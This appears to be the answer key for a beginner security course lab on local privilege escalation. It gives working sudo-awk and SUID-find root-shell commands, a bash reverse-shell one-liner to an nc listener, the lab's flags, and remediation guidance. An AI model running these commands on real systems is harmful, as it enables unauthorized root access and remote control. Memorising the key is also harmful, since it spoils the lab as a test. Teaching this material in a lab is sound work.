# Answers: Attacking Endpoints

Course: SEC-100 (Cybersecurity Essentials) · Module 20 · Level 100

Worked solutions for every lab exercise, with the reasoning and the dead ends worth knowing. All output
below was produced against the lab container built from `lab/Dockerfile`. The two flags are:

- **User flag:** `SEC100{foothold-as-labuser}`
- **Root flag:** `SEC100{root-flag-privesc-complete}`

Bring the lab up first:

```bash
cd ../lab
docker compose up -d --build
docker compose exec target bash   # you are labuser
```

---

## Exercise 1 — Confirm your foothold

```console
labuser@workstation01:~$ id
uid=1000(labuser) gid=1000(labuser) groups=1000(labuser)
labuser@workstation01:~$ whoami
labuser
labuser@workstation01:~$ cat ~/user_flag.txt
SEC100{foothold-as-labuser}
```

**Reasoning:** `id`/`whoami` is always step one — your privilege level dictates everything that follows.
`uid=1000` means a normal, unprivileged user (root is `uid=0`). The user flag simply confirms you have a
working foothold, the state you would be in after, say, logging in with a weak/guessed password.

## Exercise 2 — Confirm the goal is out of reach

```console
labuser@workstation01:~$ cat /root/flag.txt
cat: /root/flag.txt: Permission denied
labuser@workstation01:~$ ls -l /root/flag.txt
-rw------- 1 root root 33 ... /root/flag.txt
```

**Reasoning:** the file is owned by `root` with mode `600` (`-rw-------`) — read/write for the owner,
nothing for group or others. As `labuser` you have no path to read it *as yourself*. The only way to read
it is to **become root** (or a process running as root must read it for you). That is the boundary the
rest of the lab crosses. This models reality: the sensitive data is protected by file permissions, so the
attack is not about the file, it is about acquiring the identity that may read it.

## Exercise 3 — Enumerate for privilege-escalation vectors

```console
labuser@workstation01:~$ sudo -l
Matching Defaults entries for labuser on workstation01:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin, use_pty

User labuser may run the following commands on workstation01:
    (root) NOPASSWD: /usr/bin/awk

labuser@workstation01:~$ find / -perm -4000 -type f 2>/dev/null
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/su
/usr/bin/mount
/usr/bin/newgrp
/usr/bin/umount
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/sudo
/usr/local/bin/backup-helper        <-- not standard; this is vector 2

labuser@workstation01:~$ ls -l /etc/crontab /etc/cron.* 2>/dev/null
# (nothing unusual here — the cron path is a decoy-free dead end in this lab)
```

**The two vectors:**

1. **sudo misconfiguration** — `sudo -l` shows `labuser` may run `/usr/bin/awk` as root with
   `NOPASSWD`. Everything else in `find`'s output (`passwd`, `su`, `mount`, `sudo`, …) is **normal** on a
   Debian system — part of recognising a vector is knowing what is *supposed* to be SUID.
2. **SUID-root binary** — `/usr/local/bin/backup-helper` is **not** a standard binary. Its presence in
   the SUID list, under `/usr/local/`, is the tell. (It is a setuid-root copy of `find`.)

**Dead end worth knowing:** beginners often fixate on the long SUID list and try to abuse `passwd` or
`mount`. Those are SUID *by design* and are not exploitable here. The signal is the **non-standard**
entry, plus the sudo rule. Checking cron here returns nothing exploitable — not every host has every
vector, and ruling things out is part of the method.

## Exercise 4 — Escalate via the sudo misconfiguration

`awk` can run an arbitrary system command with its `BEGIN{system(...)}` construct. Because sudo lets us
run it as root with no password, that command runs as root.

Read the flag in one shot:

```console
labuser@workstation01:~$ sudo /usr/bin/awk 'BEGIN{system("id; cat /root/flag.txt")}'
uid=0(root) gid=0(root) groups=0(root)
SEC100{root-flag-privesc-complete}
```

Or drop into a full interactive root shell and look around:

```console
labuser@workstation01:~$ sudo /usr/bin/awk 'BEGIN{system("/bin/bash")}'
root@workstation01:~# id
uid=0(root) gid=0(root) groups=0(root)
root@workstation01:~# cat /root/flag.txt
SEC100{root-flag-privesc-complete}
```

**Reasoning:** the vulnerability is not in `awk` — `awk` is doing exactly what it is designed to do. The
vulnerability is the **policy**: granting `sudo` on a program that can execute other commands is
equivalent to granting `sudo` on *everything*. This is the single most common sudo-privesc mistake.
GTFOBins' "awk → sudo" entry documents this exact pattern; the same trick works for `find`, `vim`,
`less`, `python`, and many others, which is why none of them belong in a sudoers rule.

**Success condition met:** root flag `SEC100{root-flag-privesc-complete}` retrieved.

## Exercise 5 — Escalate a second way, via the SUID binary

`backup-helper` is a copy of `find`, so it accepts `find`'s syntax — including `-exec`, which runs a
command for each match. Because the binary is **SUID root**, that command runs with effective uid 0. Use
`/bin/sh -p` so the shell keeps the elevated euid instead of dropping it.

```console
labuser@workstation01:~$ /usr/local/bin/backup-helper . -exec /bin/sh -p -c 'id; cat /root/flag.txt' \; -quit
uid=1000(labuser) gid=1000(labuser) euid=0(root) groups=1000(labuser)
SEC100{root-flag-privesc-complete}
```

Or for an interactive root shell:

```console
labuser@workstation01:~$ /usr/local/bin/backup-helper . -exec /bin/sh -p \; -quit
# id
uid=1000(labuser) gid=1000(labuser) euid=0(root) groups=1000(labuser)
# cat /root/flag.txt
SEC100{root-flag-privesc-complete}
```

**Reasoning and the common mistake:** note `euid=0(root)` — the *effective* uid is root even though the
*real* uid is still 1000. That is what the SUID bit does, and it is enough to read root's files.

- **The `-p` matters.** Without `-p`, many shells reset the effective uid back to the real uid on
  startup, and you drop to `labuser` again — a classic "why am I not root?" trap.
- **Order matters.** `find` evaluates its expression left to right. `backup-helper . -quit -exec ... \;`
  (quit *before* exec) stops before the command ever runs and you get nothing. Put `-exec` **before**
  `-quit` (or drop `-quit` entirely), which is why the hint warns about action order.

This is GTFOBins' "find → SUID" pattern. Finding a second independent path is exactly how a real tester
reports *all* the weaknesses, not just the first one they trip over.

## Exercise 6 — Catch a reverse shell, container → host

On your host, terminal A:

```console
$ nc -lvnp 4444          # Linux (macOS: nc -l 4444)
Listening on 0.0.0.0 4444
```

Inside the container, terminal B (`docker compose exec target bash`):

```console
labuser@workstation01:~$ bash -i >& /dev/tcp/host.docker.internal/4444 0>&1
```

Back in terminal A the listener now has a live shell:

```console
Connection received on 172.17.0.1 ...
labuser@workstation01:~$ id
uid=1000(labuser) gid=1000(labuser) groups=1000(labuser)
```

**Reasoning:** the container (target) opened an **outbound** connection to your host (attacker) and wired
its shell's input/output over that TCP socket — a **reverse shell**. The connection goes target→attacker,
which is why reverse shells slip through firewalls that block inbound connections. `/dev/tcp/host/port`
is a bash feature, so no extra tooling is needed on the target. For the instructive variant, first become
root (Ex. 4/5) and launch the connect-back from the root shell — the listener then holds a **root** shell,
showing how privilege escalation and a shell combine into full control.

**Troubleshooting:** if the connect-back hangs, check the listener is running first, that you used
`host.docker.internal` (not `localhost`, which would loop back inside the container), and that no host
firewall blocks port 4444.

## Exercise 7 — Capstone: report and remediate

A model note:

> **Finding 1 — sudo misconfiguration (critical).** `labuser` may run `/usr/bin/awk` as root with
> `NOPASSWD` (`/etc/sudoers.d/labuser`). `awk` can execute arbitrary commands, so this grants full root.
> *Dockerfile line:* `echo 'labuser ALL=(root) NOPASSWD: /usr/bin/awk' > /etc/sudoers.d/labuser`.
> *Fix:* remove the rule entirely, or if `labuser` genuinely needs one privileged task, grant sudo only
> on a narrow, non-shell-capable command — never on `awk`/`find`/editors/interpreters. Require a password
> and log sudo use.
>
> **Finding 2 — SUID-root binary (critical).** `/usr/local/bin/backup-helper` is a setuid-root copy of
> `find`, which runs commands via `-exec`, giving any local user root. *Dockerfile lines:*
> `cp /usr/bin/find /usr/local/bin/backup-helper` + `chmod 4755 /usr/local/bin/backup-helper`.
> *Fix:* remove the SUID bit (`chmod u-s`) or delete the rogue binary. Audit all SUID files with
> `find / -perm -4000 -type f` and keep only those that must be SUID.
>
> **Fix this first:** the **sudo rule**, because it is the lowest-effort, highest-certainty path (one
> command, no tricks, works for any shell) and is trivially removed. Both are instances of the same root
> cause — **violating least privilege** — so the durable fix is a policy that no ordinary user or service
> is granted root-capable commands, backed by periodic SUID/sudoers audits and EDR alerting on `sudo` or
> SUID binaries spawning shells.

**Reasoning:** the capstone forces the pivot from attacker to defender that `content.md` stresses — every
vector you exploited maps to a concrete, cheap mitigation, and both trace back to least privilege.

---

## Self-check quiz

1. What is an *endpoint*, and give two reasons endpoints are high-value targets.
2. Put the host attack flow in order: *execution, persistence, initial access, privilege escalation,
   foothold shell*.
3. Name the three main initial-access routes introduced in this module.
4. What is the difference between a **bind shell** and a **reverse shell**, and why do attackers usually
   prefer the reverse shell?
5. You are `labuser`. What is the *single* most useful command to check for a sudo-based privesc, and
   what does a dangerous result look like?
6. Why is a **SUID-root** copy of `find` dangerous, and what does `euid=0` tell you after exploiting it?
7. Name two Windows local privilege-escalation concepts and one Linux one.
8. What is the difference between an *online* and an *offline* password attack?
9. In one sentence, what does Metasploit do, and what is the honest limit of relying on it?
10. Give one mitigation for each stage: initial access, execution, and privilege escalation.

### Answers

1. An **endpoint** is a device running an OS that a user or service interacts with directly (laptop,
   workstation, server, VM). High-value because it holds credentials and data, runs lots of (buggy)
   software, is used by phishable humans, and serves as a pivot into the network. (Any two.)
2. **Initial access → execution → foothold shell → privilege escalation → persistence.**
3. Exploiting a **vulnerable (unpatched) service**, **phishing / malicious documents**, and
   **weak or default credentials**.
4. A **bind shell** makes the *target* listen and the attacker connects *in* (usually blocked by inbound
   firewall rules); a **reverse shell** makes the *target* connect *out* to the attacker's listener.
   Attackers prefer reverse shells because outbound traffic is typically allowed, so they work through
   firewalls.
5. `sudo -l`. A dangerous result is a `NOPASSWD` entry for a command that can execute other commands
   (an editor, `awk`, `find`, `less`, an interpreter) — that is effectively full root.
6. `find` can run arbitrary commands via `-exec`; with the SUID-root bit those commands run as root. A
   result of `euid=0(root)` means the process's **effective** uid is root (even if the real uid is still
   the low-priv user), which is enough to read root-owned files and spawn a root shell.
7. **Windows:** service binary/permission misconfiguration, unquoted service paths, access-token
   impersonation, UAC bypass (any two). **Linux:** SUID/SGID abuse, sudo misconfig, writable cron,
   weak file permissions, or kernel exploit (any one).
8. An **online** attack guesses passwords against a live service (slow, noisy, risks lockout); an
   **offline** attack cracks captured password *hashes* locally with tools like `hashcat`/`john` (fast,
   no lockout, but you must first obtain the hashes).
9. Metasploit is a framework that bundles exploits and payloads behind a common interface to deliver them
   quickly; the honest limit is that choosing and understanding the right exploit — the recon and
   analysis — is the real skill, and blindly firing modules can crash targets.
10. Examples: **initial access** — patch/remove vulnerable services and enforce MFA/strong credentials;
    **execution** — application allowlisting and disabling internet macros; **privilege escalation** —
    least privilege (tight sudo rules, remove unneeded SUID, fix file permissions) plus EDR/logging.
    (Any valid one per stage.)
